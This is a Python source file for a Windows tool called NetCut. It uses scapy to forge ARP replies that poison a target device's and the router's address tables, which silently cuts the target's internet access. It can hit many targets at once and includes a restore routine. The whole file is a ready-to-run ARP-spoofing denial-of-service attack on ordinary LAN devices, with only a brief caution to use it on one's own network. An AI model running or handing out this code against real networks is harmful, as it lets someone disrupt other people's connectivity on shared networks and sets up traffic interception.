"""
NetCut — cut a device's internet on YOUR OWN LAN. NO extra hardware.

How it works (the classic ARP technique, same as the NetCut app):
your laptop is connected to the network like everyone else, so it
can send normal LAN frames — no monitor mode, no injection adapter.
It tells the target device "the router is at MY address" and tells
the router "the target is at MY address", then simply does not
forward anything. The target stays connected to the WiFi but its
internet dies. Stopping re-sends the true addresses and the target
comes back within seconds.

Needs: Npcap (free software) + scapy — because Windows only lets
programs send raw LAN frames through Npcap. Still zero hardware.

Use it only on your own network / devices you own.
"""

import re
import subprocess
import threading
import time


def parse_default_gateway(ipconfig_text):
    """
    Pull the default gateway IPv4 out of `ipconfig` output.

    Windows quirk: when IPv6 is on, the gateway line shows the IPv6
    address first and the IPv4 gateway sits alone on the next,
    indented line — so look at the following lines too, stopping at
    the next labelled field (the ones with ' . . . :' dots).
    """
    lines = ipconfig_text.splitlines()
    for i, line in enumerate(lines):
        if "default gateway" not in line.lower():
            continue
        for cand in [line] + lines[i + 1:i + 4]:
            if cand is not line and " . . ." in cand:
                break
            m = re.search(r"(\d+\.\d+\.\d+\.\d+)", cand)
            if m:
                return m.group(1)
    return None


def parse_route_gateway(route_text):
    """Fallback: the 0.0.0.0 row of `route print -4`."""
    for line in route_text.splitlines():
        parts = line.split()
        if (len(parts) >= 3 and parts[0] == "0.0.0.0"
                and parts[1] == "0.0.0.0"
                and re.fullmatch(r"\d+\.\d+\.\d+\.\d+", parts[2])):
            return parts[2]
    return None


def default_gateway():
    out = subprocess.run(["ipconfig"], capture_output=True, text=True,
                         timeout=15)
    gw = parse_default_gateway(out.stdout or "")
    if gw:
        return gw
    out = subprocess.run(["route", "print", "-4"], capture_output=True,
                         text=True, timeout=15)
    return parse_route_gateway(out.stdout or "")


def my_ip_and_mac_for(target_ip):
    """This machine's IP/MAC on the interface that reaches target_ip."""
    from scapy.all import conf
    route = conf.route.route(target_ip)
    iface, src_ip, _gw = route[0], route[1], route[2]
    mac = None
    try:
        from scapy.arch.windows import get_windows_if_list
        for i in get_windows_if_list():
            if i.get("name") == str(iface) or i.get("ips") and src_ip in i.get("ips", []):
                mac = i.get("mac")
                if mac:
                    break
    except Exception:
        pass
    if not mac:
        from scapy.all import get_if_hwaddr
        mac = get_if_hwaddr(iface)
    return str(iface), src_ip, mac


def mac_of(ip):
    """Resolve a LAN IP to a MAC via ping + ARP table."""
    subprocess.run(["ping", "-n", "1", "-w", "800", ip],
                   capture_output=True, timeout=5)
    out = subprocess.run(["arp", "-a", ip], capture_output=True,
                         text=True, timeout=10)
    m = re.search(r"([0-9a-fA-F]{2}(?:-[0-9a-fA-F]{2}){5})",
                  out.stdout or "")
    return m.group(1).replace("-", ":").upper() if m else None


class NetCutSession:
    """
    Cut MANY devices at once. One session, one poison loop:

        s = NetCutSession()
        s.add("192.168.1.72")      # cut this device
        s.add("192.168.1.73")      # and this one too
        s.remove("192.168.1.72")   # give that one back
        s.restore_all()            # give everyone back
    """

    def __init__(self, log=print):
        self.log = log
        self._targets = {}          # ip -> mac
        self._lock = threading.Lock()
        self._running = False
        self._ctx = None            # (gateway_ip, gateway_mac, iface, my_mac)

    @property
    def targets(self):
        with self._lock:
            return sorted(self._targets)

    def _context(self, any_ip):
        if self._ctx:
            return self._ctx
        gateway_ip = default_gateway()
        if not gateway_ip:
            raise RuntimeError("could not find the default gateway "
                               "(are you connected to the network?)")
        iface, _src_ip, my_mac = my_ip_and_mac_for(any_ip)
        gateway_mac = mac_of(gateway_ip)
        if not gateway_mac:
            raise RuntimeError("could not resolve the gateway MAC "
                               "address on the LAN")
        self._ctx = (gateway_ip, gateway_mac, iface, my_mac)
        return self._ctx

    def add(self, target_ip):
        from scapy.all import ARP, Ether, sendp  # noqa: F401
        gateway_ip, _gm, _if, _mm = self._context(target_ip)
        target_mac = mac_of(target_ip)
        if not target_mac:
            raise RuntimeError(f"could not resolve {target_ip}'s MAC "
                               "address (is it awake on the LAN?)")
        with self._lock:
            self._targets[target_ip] = target_mac
            first = not self._running
            self._running = True
        self.log(f"[*] NetCut ON for {target_ip} ({target_mac}) via "
                 f"gateway {gateway_ip} — no monitor hardware involved")
        if first:
            threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self):
        from scapy.all import ARP, Ether, sendp
        while True:
            with self._lock:
                items = list(self._targets.items())
                if not items:
                    self._running = False
                    return
            gateway_ip, gateway_mac, iface, my_mac = self._ctx
            frames = []
            for tip, tmac in items:
                frames.append(Ether(dst=tmac, src=my_mac) / ARP(
                    op=2, psrc=gateway_ip, hwsrc=my_mac,
                    pdst=tip, hwdst=tmac))
                frames.append(Ether(dst=gateway_mac, src=my_mac) / ARP(
                    op=2, psrc=tip, hwsrc=my_mac,
                    pdst=gateway_ip, hwdst=gateway_mac))
            sendp(frames, iface=iface, verbose=False)
            time.sleep(2)

    def _restore(self, target_ip, target_mac):
        from scapy.all import ARP, Ether, sendp
        gateway_ip, gateway_mac, iface, _mm = self._ctx
        frames = [
            Ether(dst=target_mac, src=gateway_mac) / ARP(
                op=2, psrc=gateway_ip, hwsrc=gateway_mac,
                pdst=target_ip, hwdst=target_mac),
            Ether(dst=gateway_mac, src=target_mac) / ARP(
                op=2, psrc=target_ip, hwsrc=target_mac,
                pdst=gateway_ip, hwdst=gateway_mac),
        ]
        for _ in range(3):
            sendp(frames, iface=iface, verbose=False)
            time.sleep(0.3)

    def remove(self, target_ip):
        with self._lock:
            target_mac = self._targets.pop(target_ip, None)
        if target_mac and self._ctx:
            self._restore(target_ip, target_mac)
        self.log(f"[*] NetCut OFF for {target_ip} — restored")

    def restore_all(self):
        for ip in self.targets:
            self.remove(ip)


def start_cut(target_ip, log=print):
    """Single-target convenience wrapper around NetCutSession."""
    try:
        import scapy  # noqa: F401
    except ImportError as e:
        raise RuntimeError("scapy is not installed — run: "
                           "pip install -r requirements.txt") from e
    session = NetCutSession(log=log)
    session.add(target_ip)
    return session.restore_all
